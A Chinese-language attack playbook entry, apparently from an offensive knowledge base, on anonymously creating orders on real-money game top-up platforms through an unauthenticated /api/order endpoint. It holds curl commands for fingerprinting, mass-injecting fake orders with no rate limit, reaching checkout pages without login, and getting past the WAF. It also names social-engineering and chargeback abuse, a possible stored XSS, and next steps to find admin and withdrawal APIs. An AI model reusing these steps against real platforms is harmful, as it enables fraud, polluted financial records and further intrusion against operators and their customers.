## 一、适用面与前置
- 目标类型：游戏充值/代充、点卡、虚拟商品类真实资金平台（自研 JSON API 网关 `/api/*`，响应包裹 `{code:200,message,payload}`）。
- 前置：仅需 HTTPS 出网；**无需账号/Cookie/Token/签名，无图形验证码，无频率限制**。
- 环境：代理环境用 `--proxy http://127.0.0.1:7891` 或 `--noproxy '*'` 直连；**必须带浏览器 UA**（UA 置空易被前置 WAF 拦）；DNS 被 fake-ip 劫持时 `--resolve <domain>:443:<源站IP>`。
- 同族只读面（商品/成本价/支付通道）见 KB 条目 `游戏充值平台-api-网关未鉴权读取面-...`（id 689），本条专讲**写面：匿名建单**。

## 二、复现步骤

### 0) 指纹
```bash
curl -sk --proxy http://127.0.0.1:7891 -A "$UA" 'https://<TARGET>/api/payment-method'
# 期望 {"code":200,"message":"data successfully retrieved","payload":[{"id":1,"vendor":"manual","slug":"balance","currency_code":"PHP"},{"id":2,"vendor":"mpay","slug":"PH_GCASH_URL"},{"id":3,"vendor":"mpay","slug":"PH_MAYA_URL"}]}
```

### 1) 取 product_item_id（建单必需）
```bash
curl -sk --proxy http://127.0.0.1:7891 -A "$UA" \
 'https://<TARGET>/api/product-items/304?currency_code=PHP'
# 200 payload[].{id:6307, code:"28990", name:"1 Month", total_price:618.91, ...}
```
记下 `payload[].id`（本例 6307）与 `payment_method_id`（取上一步 payment-method 的 id，本例 1）。

### 2) 匿名建单（核心判据）
```bash
curl -sk --proxy http://127.0.0.1:7891 -A "$UA" -X POST \
 'https://<TARGET>/api/order?' \
 -H 'Content-Type: application/json' \
 -d '{"product_item_id":6307,"payment_method_id":1,
 "cust_phone_number":"0812345678","cust_email":"test@example.com",
 "cust_account":"{\"additional_info\":\"https://example.com/x\"}",
 "discount_code":"","qty":1,"currency_code":"PHP"}'
```
命中回显（脱敏保留结构）：
```json
{"code":200,"payload":{"id":928379,"code":"INVYEQ2FK09H","status":"pending","total_price":0,
 "payment_url":"https://<TARGET>/api/checkout/hold/fwPwjDYbOPCJeoyhtsy0GsFQSDDNa4KYPb3nzfJJ",
 "payment_id":"hold_fwPwjDYbOPCJeoyhtsy0GsFQSDDNa4KYPb3nzfJJ",
 "expired_at":"2026-11-09 07:24:47"}}
```
判据：`code==200` 且返回自增 `id` + 业务单号 `code` + `status=pending` + **48 位 `payment_url` token**。连续发 >20 次仍全 200 即证明**无频限/无验证码**。
- `cust_account` 是 JSON 字符串（二次编码），`additional_info` 可放任意 URL —— 留意是否被支付页/后台渲染（潜在存储型 XSS/社工跳转面）。
- `payment_method_id` 换成任一真实通道 id（如 mpay 的 PH_GCASH_URL）可走到真实支付页。

### 3) 支付页匿名可达（验证 token 是终端可用凭据）
```bash
curl -sk --proxy http://127.0.0.1:7891 -A "$UA" -o /dev/null -w '%{http_code}\n' \
 'https://<TARGET>/api/checkout/hold/<48位token>'
```
返回 200/302 到收银台即说明该 checkout hold 页零登录可打开（社工/结算侧利用面）。

### 4) 负控 + 阴性对照（必做）
```bash
# 负控：订单列表受鉴权
curl -sk --proxy http://127.0.0.1:7891 -A "$UA" -o /dev/null -w 'list %{http_code} %{redirect_url}\n' \
 'https://<TARGET>/api/order?page=1'
# 阴性：查单端点对任何 code 恒 not found，不能读他人订单
curl -sk --proxy http://127.0.0.1:7891 -A "$UA" \
 'https://<TARGET>/api/order/lookup?code=INVYEQ2FK09H'
```
实测结果：
- `GET /api/order?page=1` → **302 → `/ops-access-<hash>`**（后台入口做了路径混淆，别拿 `/login` 当基线）→ 说明鉴权层存在，属**建单路由选择性漏挂**。
- `GET /api/order/lookup?code=<刚造的真单>` → **400 `{"message":"Order not found"}`**，对 id/code 各种试都恒 not found → **不构成他单 IDOR**（勿据此报 IDOR）。

## 三、判定成立的三件证据
1. 匿名 POST /api/order → 200 返回真实自增 id + pending 单号 + payment_url token；
2. 连发多次无验证码无 429 → 可批量注入伪单；
3. 反向对照：订单列表接口 302 到后台 → 属漏挂而非全站裸奔。

## 四、失败时的常见原因
- **404/405**：路径前缀不同 → 试 `/api/v1/order`、`/v2/`，或从首页 JS bundle grep `/api/order` 提真实前缀；有的网关要求 POST 到 `/api/order/`（带尾斜杠）或 `/api/order/create`。
- **422/400 校验失败**：`product_item_id` 必须用 target 币种下真实存在的 id（先第 1 步列表确认）；`cust_account` 必须是**字符串化的 JSON**，直接传对象会 400；缺 `currency_code` 可能默认币种错而不命中。
- **403 且 body 是 HTML**：前置 WAF（UA/Referer/Accept 校验）→ 补完整 Chrome UA + `Accept: application/json` + `Origin: https://<TARGET>`。
- **返回 SPA 外壳 HTML**：DNS fake-ip/CDN 兜底 → `--resolve` 钉源站 IP。
- **payment_url 拿到了但页面 404**：hold token 有 `expired_at`（本例约 30 分钟），过期即失效，重新建单。
- **想读别人订单**：`/order/lookup` 已实测恒 not found，别在这上面耗时；改从后台 API 面（`/ops-access-*` 入口的 JS bundle）找真实列表接口。

## 五、边界与后续
- 本面产出**订单注入 + 匿名支付页**，本身不直接取得提现权限；价值在于：①污染目标订单/对账表；②产出可匿名打开的真实充值支付页（社工/退款争议）；③验证资金链路到「支付页」这一跳。
- 后续：后台入口 `/ops-access-<hash>` 的 JS bundle 逆向找管理/提现 API；结合会话/权限绕过；或走上游组件已知漏洞。
- 入库/报告时对客户名与真实域名脱敏为目标代号。
